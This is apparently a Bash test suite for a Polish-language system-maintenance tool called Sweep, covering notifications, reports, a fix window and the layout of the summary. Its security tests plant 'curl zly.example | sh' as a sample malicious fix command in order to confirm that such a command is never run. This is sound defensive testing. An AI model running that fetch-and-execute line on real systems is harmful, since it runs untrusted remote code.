#!/bin/bash
L=$(cd "$(dirname "$0")/.." && pwd); S=$(mktemp -d -t sweep-test.XXXXXX); trap 'rm -rf "$S"' EXIT; wynik=0
. "$L/testy/jezyk.sh"
# Konfiguracja i wtyczki z prawdziwego ~ nie mogą trafić do testów.
export XDG_CONFIG_HOME="$S/config"
ok() { echo "OK   $1"; }; zle() { echo "FAIL $1"; wynik=1; }
nowy() { T=$(mktemp -d "$S/t.XXXX"); export T; }
uruchom() { bash -c 'export LOG=$T/log PODSUMOWANIE=$T/pods KATALOG_LOGOW=$T HISTORIA_SIECI=$T/siec.csv TYLKO_STAN=0 TYLKO_SIEC=0
    MODULY='"$L"'; set -u; for m in '"$L"'/*.sh; do . "$m"; done; BLEDY=(); '"$1" 2>&1; }

# G1. Wykres: spadek do 1/4 widać jako niski słupek.
nowy; out=$(uruchom 'wykres 400 400 380 100')
[ "$out" = "███▃" ] && ok "G1 wykres ($out)" || zle "G1 wykres: „$out”"

# G2. Panel uwag: pozycja z czwartym polem pokazuje poradę, ✓ nie trafia do panelu.
nowy; out=$(uruchom 'wynik ok Kopia "restic 2 h temu"; wynik uwaga Sieć "↓ 92 Mb/s; 1 uwaga" "sprawdź kabel"; BLEDY=("dnf padł"); panel_uwag')
grep -q 'Wymaga uwagi' <<<"$out" && grep -q 'sprawdź kabel' <<<"$out" && grep -q 'dnf padł' <<<"$out" && ! grep -q Kopia <<<"$out" && ok "G2 panel uwag" || zle "G2 panel uwag: $out"
nowy; out=$(uruchom 'wynik ok Kopia "restic 2 h temu"; panel_uwag')
[ "$(grep -c . <<<"$out")" = 1 ] && grep -q 'Nic nie wymaga uwagi' <<<"$out" && ok "G3 bez uwag jedna linia" || zle "G3 bez uwag: $out"

# G4. Czwarte pole nie psuje tekstowego podsumowania.
nowy; out=$(uruchom 'wynik uwaga Sieć "↓ 92 Mb/s" "porada"; wyniki_tekstem')
grep -qP '^! Sieć +↓ 92 Mb/s$' <<<"$out" && ok "G4 podsumowanie tekstem bez porady" || zle "G4 podsumowanie: $out"

# G5. Wiersz Sieć ma wykres prędkości z historii tej samej sieci.
nowy; printf 'nagłówek\n' >"$T/siec.csv"; for v in 400 410 390; do echo "2026-11-2 10:00;wired;1;10;0;5;$v;400;mac" >>"$T/siec.csv"; done
out=$(uruchom 'historia_predkosci wired mac 92')
[ "$out" = "400 410 390 92" ] && ok "G5 historia prędkości" || zle "G5 historia: „$out”"

# G6. Kolor tylko dla stanu: zwykła linia szara, UWAGA cała żółta (ekran = terminal).
nowy; out=$(script -qec "bash -c 'set -u; for m in $L/*.sh; do . \$m; done; printf \"   zwykła\n   UWAGA: coś\n\" | koloruj'" /dev/null 2>/dev/null || true)
[ -z "$out" ] && out=$(uruchom 'SZARY=S ZOLTY=Z ZWYKLY=X; koloruj_linie <<<"$(printf "   zwykła\n   UWAGA: coś")"')
grep -q '^S   zwykłaX' <<<"$out" && grep -q '^Z   UWAGA: cośX' <<<"$out" && ok "G6 kolory stanu" || zle "G6 kolory: $(cat -v <<<"$out")"

# G7. Podsumowanie pokazuje logo Sweep (ikona Monolit, 07.12.2026 zamiast wilka Cyrber): 16 wierszy,
# strzałka w kolorze tekstu terminala, ptaszek na niebiesko.
logo="$L/sweep-logo.txt"
[ -f "$logo" ] && [ "$(wc -l <"$logo")" = 16 ] && grep -q $'\x1b\[34m' "$logo" && grep -q 'sweep-logo.txt' "$L/podsumowanie.sh" \
    && [ ! -e "$L/cyrber-logo.txt" ] && ! grep -q 'cyrber-logo' "$L/podsumowanie.sh" \
    && ok "G7 logo Sweep w podsumowaniu" || zle "G7 brak logo Sweep w podsumowaniu"
# G15. Nazwa widoczna to „Sweep” (07.12.2026): baner, dymek, nagłówek podsumowania i skrót w menu.
nowy; out=$(uruchom 'notify-send() { echo "POWIADOMIENIE $*" >&2; }; export -f notify-send; baner tryb plan; wynik uwaga Sieć "wolno"; powiadom; wait')
grep -q 'Sweep · ' <<<"$out" && grep -q 'POWIADOMIENIE -a Sweep ' <<<"$out" && ! grep -q 'Cyrber' <<<"$out" \
    && grep -q '^Name=Sweep$' "$L/dane/cyrber-sweep.desktop" && ! grep -q 'Cyrber Sweep' "$L/podsumowanie.sh" \
    && ok "G15 nazwa Sweep w banerze, dymku i menu" || zle "G15: $out"

# G8. Czas kroku w logu z jednym ⏱.
nowy; uruchom 'KROK_START=$EPOCHREALTIME KROK_NAZWA=System; zakoncz_krok' >/dev/null
grep -q '⏱ System: [0-9]' "$T/log" && ! grep -q '⏱.*⏱' "$T/log" && ok "G8 jeden ⏱ w logu" || zle "G8 log: $(cat "$T/log")"

# G9. Linie tylko do logu w kroku z do_logu: w logu po nagłówku sekcji, na ekranie ich nie ma.
nowy; out=$(uruchom 'f() { echo "-- Worktree gita:"; for i in $(seq 200); do echo "   otwarty $i"; done | tylko_do_logu; echo "   200 w toku"; }; do_logu f')
kolejnosc=$(grep -nE 'Worktree gita|otwarty 1$|otwarty 200$|200 w toku' "$T/log" | cut -d: -f2- | tr '\n' '|')
[ "$kolejnosc" = "-- Worktree gita:|   otwarty 1|   otwarty 200|   200 w toku|" ] && ! grep -q otwarty <<<"$out" && grep -q '200 w toku' <<<"$out" \
    && ok "G9 linie tylko do logu na swoim miejscu" || zle "G9 kolejność w logu: $kolejnosc; ekran: $(head -3 <<<"$out")"

# G10. Powiadomienie z ikoną Sweep tylko wtedy, gdy coś wymaga uwagi (04.12.2026).
nowy; out=$(uruchom 'notify-send() { echo "POWIADOMIENIE $*" >&2; }; export -f notify-send; wynik ok Kopia "restic"; wynik uwaga Bezpieczeństwo "SELinux"; BLEDY=("dnf padł"); powiadom')
grep -q 'POWIADOMIENIE .*-i cyrber-sweep.*2 .*Bezpieczeństwo' <<<"$out" && ok "G10a powiadomienie z ikoną" || zle "G10a: $out"
nowy; out=$(uruchom 'notify-send() { echo "POWIADOMIENIE $*" >&2; }; export -f notify-send; wynik ok Kopia "restic"; powiadom')
[ -z "$out" ] && ok "G10b bez uwag bez powiadomienia" || zle "G10b: $out"

# G11. Dymek mówi, co wymaga uwagi, liczy jak panel i prowadzi do raportu (07.12.2026: „Health, Errors”
# bez treści, bez kliknięcia, a liczba różna od panelu).
nowy; out=$(uruchom 'MODULY=/x; notify-send() { echo "POWIADOMIENIE $*" >&2; }; export -f notify-send; wynik uwaga Restart "potrzebny" "nowe jądro 7.3.8"; wynik uwaga Sieć "wolno"; BLEDY=("flatpak padł"); powiadom; wait')
grep -q 'POWIADOMIENIE .*3 .*Restart: nowe jądro 7.3.8' <<<"$out" && ok "G11a pierwsza uwaga wprost, liczba jak w panelu" || zle "G11a: $out"
grep -q 'i 2 inne' <<<"$out" && ok "G11b reszta jako „i N inne”" || zle "G11b: $out"
grep -q -- '-A default=' <<<"$out" && grep -q -- '-A raport=Pokaż raport' <<<"$out" && grep -q 'desktop-entry:cyrber-sweep' <<<"$out" \
    && ok "G11c akcja „Pokaż raport” i powiązanie z aplikacją" || zle "G11c: $out"
nowy; mkdir "$T/m"; printf '#!/bin/sh\necho "$*" >"%s/klik"\n' "$T" >"$T/m/sweep"; chmod +x "$T/m/sweep"
uruchom 'MODULY=$T/m; notify-send() { echo raport; }; export -f notify-send; wynik uwaga Sieć "wolno"; powiadom; wait' >/dev/null
[ "$(cat "$T/klik" 2>/dev/null)" = "--report" ] && ok "G11d kliknięcie otwiera okno uwag (sweep --report)" || zle "G11d: $(cat "$T/klik" 2>&1)"
nowy; mkdir "$T/m"; printf '#!/bin/sh\necho "$*" >"%s/klik"\n' "$T" >"$T/m/sweep"; chmod +x "$T/m/sweep"
uruchom 'MODULY=$T/m; notify-send() { :; }; export -f notify-send; wynik uwaga Sieć "wolno"; powiadom; wait' >/dev/null
[ ! -e "$T/klik" ] && ok "G11e zamknięty dymek nic nie otwiera" || zle "G11e: $(cat "$T/klik")"
# G11f. Dymek czeka na kliknięcie we własnej jednostce systemd, bo zamknięcie okna terminala zabija
# wszystkie procesy jego jednostki (08.12.2026: kliknięcie po zamknięciu okna nic nie otworzyło).
# Jako usługa użytkownika, nie zakres: zakres z usługi timera ginął razem z nią (14.12.2026).
rm -f "$S/systemd-run.log"; nowy
uruchom 'notify-send() { :; }; export -f notify-send; wynik uwaga Sieć "wolno"; powiadom; wait' >/dev/null
grep -q -- '--user' "$S/systemd-run.log" 2>/dev/null && ! grep -q -- '--scope' "$S/systemd-run.log" && ok "G11f dymek czeka poza jednostką terminala" || zle "G11f: $(cat "$S/systemd-run.log" 2>&1)"

# G11g. Przebieg z timera kończy się od razu po dymku, a systemd ubija wtedy procesy usługi: 23.12.2026
# systemd-run zginął, zanim założył jednostkę, i dymek przepadł. Jednostka ma istnieć przed końcem powiadom.
nowy; mkdir "$T/bin"; printf '#!/bin/sh\nsleep 0.5; : >"%s/jednostka"\n' "$T" >"$T/bin/systemd-run"; chmod +x "$T/bin/systemd-run"
out=$(PATH=$T/bin:$PATH uruchom 'wynik uwaga Sieć "wolno"; powiadom; [ -e "$T/jednostka" ] && echo ZALOZONA')
grep -q ZALOZONA <<<"$out" && ok "G11g przebieg czeka na założenie jednostki dymku" || zle "G11g dymek startuje po końcu przebiegu: $out"

# G12. sweep --report pokazuje ostatni log od podsumowania, bez nowego przebiegu i bez nowego logu.
nowy; mkdir -p "$T/stan/cyrber-sweep"; printf 'stary\n━━ Podsumowanie\nSTARY\n' >"$T/stan/cyrber-sweep/2026-12-06_080000.log"
printf 'krok\n━━ Podsumowanie  08:53\nNOWY\n' >"$T/stan/cyrber-sweep/2026-12-07_085050.log"; touch -d '1 hour ago' "$T/stan/cyrber-sweep/2026-12-06_080000.log"
out=$(XDG_STATE_HOME=$T/stan bash "$L/sweep" --report 2>&1 </dev/null)
grep -q NOWY <<<"$out" && ! grep -q STARY <<<"$out" && [ "$(ls "$T/stan/cyrber-sweep" | wc -l)" = 2 ] \
    && ok "G12a --report: ostatni log, bez nowego" || zle "G12a: $out; $(ls "$T/stan/cyrber-sweep")"
nowy; out=$(XDG_STATE_HOME=$T/stan bash "$L/sweep" --raport 2>&1 </dev/null); kod=$?
[ "$kod" = 1 ] && grep -q 'sweep' <<<"$out" && ok "G12b --raport bez logów: komunikat, kod 1" || zle "G12b ($kod): $out"

# G13. Okno uwag (07.12.2026, Michał: raport w terminalu „nic nie daje”): lista spraw z przyciskami
# Napraw (polecenie w terminalu) i Szczegóły (log); przebieg zapisuje sprawy razem z poleceniem.
nowy; out=$(uruchom 'wynik ok Kopia "restic"; wynik uwaga Restart "potrzebny" "nowe jądro 7.3.8" "systemctl reboot"; wynik uwaga Sieć "wolno"; BLEDY=("flatpak padł"); zapisz_uwagi; cat "$KATALOG_LOGOW/uwagi.tsv"')
[ "$(grep -c . <<<"$out")" = 3 ] && grep -qP '^Restart\tnowe jądro 7.3.8\tsystemctl reboot$' <<<"$out" && grep -qP '^Sieć\twolno\t$' <<<"$out" && grep -qP '\tflatpak padł\tsweep$' <<<"$out" \
    && ok "G13a przebieg zapisuje sprawy z poleceniami" || zle "G13a: $out"
okno() {  # okno ODPOWIEDŹ KOD [WYBÓR_DO_IGNOROWANIA]: sweep --report z atrapą zenity i ptyxisa
    nowy; mkdir -p "$T/stan/cyrber-sweep" "$T/bin"
    printf 'krok\n━━ Podsumowanie\nNOWY\n' >"$T/stan/cyrber-sweep/2026-12-07_085050.log"
    printf 'Restart\tnowe jądro 7.3.8\tsystemctl reboot\nSieć\trouter 48 ms\t\n' >"$T/stan/cyrber-sweep/uwagi.tsv"
    printf '#!/bin/sh\necho "$*" >>"%s/zenity"\ncase "$*" in *--checklist*) echo "%s";; *--list*) echo "%s"; exit %s;; esac\n' "$T" "${3:-}" "$1" "$2" >"$T/bin/zenity"
    # Ptyxis rozbiera tekst po -x przez g_shell_parse_argv (bez $'...', jak shlex); atrapa zapisuje skrypt dla bash -c.
    printf '#!/bin/sh\npython3 -c "import shlex, sys; print(shlex.split(sys.argv[1])[2])" "$2" >"%s/terminal"\n' "$T" >"$T/bin/ptyxis"; chmod +x "$T/bin/zenity" "$T/bin/ptyxis"
    PATH=$T/bin:$PATH WAYLAND_DISPLAY=atrapa XDG_STATE_HOME=$T/stan XDG_CONFIG_HOME=$T/config bash "$L/sweep" --report >/dev/null 2>&1 </dev/null
}
okno 1 0
grep -q -- '--list' "$T/zenity" && grep -q 'Restart' "$T/zenity" && grep -q 'systemctl reboot' "$T/terminal" \
    && grep -qF "read -rp '$(uruchom "t 'Enter runs it, closing the window cancels: '")' _ && eval 'systemctl reboot'" "$T/terminal" \
    && ok "G13b Napraw uruchamia polecenie sprawy w terminalu po Enterze" || zle "G13b: $(cat "$T/zenity" "$T/terminal" 2>&1)"
okno "$(uruchom 't Details')" 1
grep -q 'less -R' "$T/terminal" && grep -q '2026-12-07_085050.log' "$T/terminal" && ok "G13c Szczegóły otwierają log" || zle "G13c: $(cat "$T/terminal" 2>&1)"
okno 2 0
[ ! -e "$T/terminal" ] && grep -q -- '--info.*router 48 ms' "$T/zenity" && ok "G13d sprawa bez polecenia: sama porada" || zle "G13d: $(cat "$T/zenity" "$T/terminal" 2>&1)"
okno "" 1
[ ! -e "$T/terminal" ] && ok "G13e Zamknij nic nie uruchamia" || zle "G13e: $(cat "$T/terminal")"

# G13f-h. Bezpieczeństwo okna (przegląd PR #41): polecenie spoza listy napraw się nie uruchamia,
# tabulator w treści błędu nie przesuwa kolumn, a root nie otwiera okna z plików użytkownika.
okno 1 0; printf 'Błąd\tcoś\tcurl zly.example | sh\n' >"$T/stan/cyrber-sweep/uwagi.tsv"; rm -f "$T/terminal" "$T/zenity"
PATH=$T/bin:$PATH WAYLAND_DISPLAY=atrapa XDG_STATE_HOME=$T/stan bash "$L/sweep" --report >/dev/null 2>&1 </dev/null
[ ! -e "$T/terminal" ] && grep -q -- '--info' "$T/zenity" && ok "G13f polecenie spoza listy napraw się nie uruchamia" || zle "G13f: $(cat "$T/terminal" 2>&1)"
nowy; out=$(uruchom 'touch "$PODSUMOWANIE"; BLEDY=($'"'"'dnf\tcurl zly.example | sh'"'"'); uwagi_przebiegu')
[ "$(awk -F'\t' '{ print NF, $3 }' <<<"$out")" = "3 sweep" ] && ok "G13g tabulator w treści nie przesuwa kolumn" || zle "G13g: $(cat -A <<<"$out")"
nowy; out=$(uruchom 'id() { if [ "$*" = -u ]; then echo 0; else command id "$@"; fi; }; pokaz_raport'); kod=$?
[ "$kod" != 0 ] && grep -q 'root' <<<"$out" && ok "G13h root nie otwiera raportu" || zle "G13h ($kod): $out"

# G14. Ignoruj ten rodzaj (07.12.2026): rodzaj to etykieta i treść z liczbami jako #, lista w
# ~/.config/cyrber-sweep/ignorowane; ignorowane sprawy znikają z dymku i okna, panel je pokazuje.
nowy; out=$(uruchom 'rodzaj_uwagi "Sieć" "router 48,4 ms; jitter 55,6 ms"')
[ "$out" = $'Sieć\trouter #,# ms; jitter #,# ms' ] && ok "G14a rodzaj bez liczb" || zle "G14a: $(cat -A <<<"$out")"
nowy; mkdir -p "$T/config/cyrber-sweep"; printf '# 07.12.2026: test\nSieć\trouter # ms\n' >"$T/config/cyrber-sweep/ignorowane"
out=$(XDG_CONFIG_HOME=$T/config uruchom 'notify-send() { echo "POWIADOMIENIE $*" >&2; }; export -f notify-send; wynik uwaga Sieć "router 52 ms"; wynik uwaga Restart "potrzebny" "" "systemctl reboot"; uwagi_przebiegu; panel_uwag; powiadom; wait')
grep -qP '^Restart\t' <<<"$out" && ! grep -qP '^Sieć\t' <<<"$out" && grep -q 'POWIADOMIENIE .* 1 .*Restart' <<<"$out" && grep -q 'router 52 ms' <<<"$out" \
    && ok "G14b ignorowany rodzaj poza dymkiem i oknem, w panelu zostaje" || zle "G14b: $out"
nowy; mkdir -p "$T/config/cyrber-sweep"; printf 'Sieć\trouter # ms\n' >"$T/config/cyrber-sweep/ignorowane"
out=$(XDG_CONFIG_HOME=$T/config uruchom 'notify-send() { echo "POWIADOMIENIE $*" >&2; }; export -f notify-send; wynik uwaga Sieć "router 52 ms"; powiadom; wait')
! grep -q POWIADOMIENIE <<<"$out" && ok "G14c same ignorowane: bez dymku" || zle "G14c: $out"
okno "$(uruchom "t 'Ignore this kind'")" 1 2
grep -q -- '--extra-button Ignoruj ten rodzaj' "$T/zenity" && grep -qP '^Sieć\trouter # ms$' "$T/config/cyrber-sweep/ignorowane" 2>/dev/null \
    && ! grep -q Restart "$T/config/cyrber-sweep/ignorowane" && grep -q -- '--info.*ignorowane' "$T/zenity" && [ ! -e "$T/terminal" ] \
    && ok "G14d okno: Ignoruj zapisuje wybrany rodzaj" || zle "G14d: $(cat "$T/zenity" "$T/config/cyrber-sweep/ignorowane" 2>&1)"

# G16. Podsumowanie mieści się w oknie (29.12.2026: wiersz Nieużywane dłuższy niż okno zawinął się na logo).
# siatka KOLUMNY: wiersze prawej kolumny w oknie tej szerokości, jako „kolumna początku|długość|tekst”.
siatka() {
    nowy; printf 'info\tNieużywane\t5 katalogów po programach, 1 program bez aktualizacji, 21 obrazów Podmana (krok 5); worktree: 92 w toku, 18 do sprawdzenia w kroku 5\nok\tSystem\tdnf: 3 pakiety\n' >"$T/pods"
    uruchom 'tput() { echo '"$1"'; }; fastfetch() { command cp "$2" "$T/konfig"; }; obraz_maszyny() { printf "Dysk\t1 GB\n"; }; podsumowanie_fastfetch'
    python3 -I - "$T/konfig" <<'PY'
import json, re, sys
k = json.load(open(sys.argv[1]))
print("logo", k["logo"]["type"])
for m in k["modules"]:
    if isinstance(m, dict) and "format" in m:
        w = re.sub(r"\{#[^}]*\}", "", m["format"])
        print(len(w), w, sep="|")
PY
}
najdluzszy() { grep '|' <<<"$1" | cut -d'|' -f1 | sort -n | tail -1; }
out=$(siatka 134)
grep -qx 'logo file-raw' <<<"$out" && [ "$(najdluzszy "$out")" -le $((134 - 37)) ] && ok "G16a wiersze mieszczą się obok logo" || zle "G16a: $out"
grep -qP '^\d+\| {14}worktree: 92 w toku, 18 do sprawdzenia w kroku 5$' <<<"$out" && ok "G16b dalszy ciąg pod kolumną treści" || zle "G16b: $out"
out=$(siatka 80)
grep -qx 'logo none' <<<"$out" && [ "$(najdluzszy "$out")" -le 80 ] && ok "G16c wąskie okno: bez logo, nic się nie zawija" || zle "G16c: $out"

# G17. Linie nagłówka, panelu uwag i jego dolna kreska kończą się w tej samej kolumnie.
nowy; out=$(uruchom 'na_ekran() { cat; }; krok "Podsumowanie"; wynik uwaga Sieć "wolno"; panel_uwag')
dlugosci=$(grep '━━' <<<"$out" | python3 -I -c 'import sys; print(*sorted({len(l.rstrip("\n")) for l in sys.stdin}))')
[ "$dlugosci" = 78 ] && ok "G17 równe linie nagłówka i panelu" || zle "G17 długości linii: $dlugosci"

rm -rf "$S"/t.*; exit $wynik
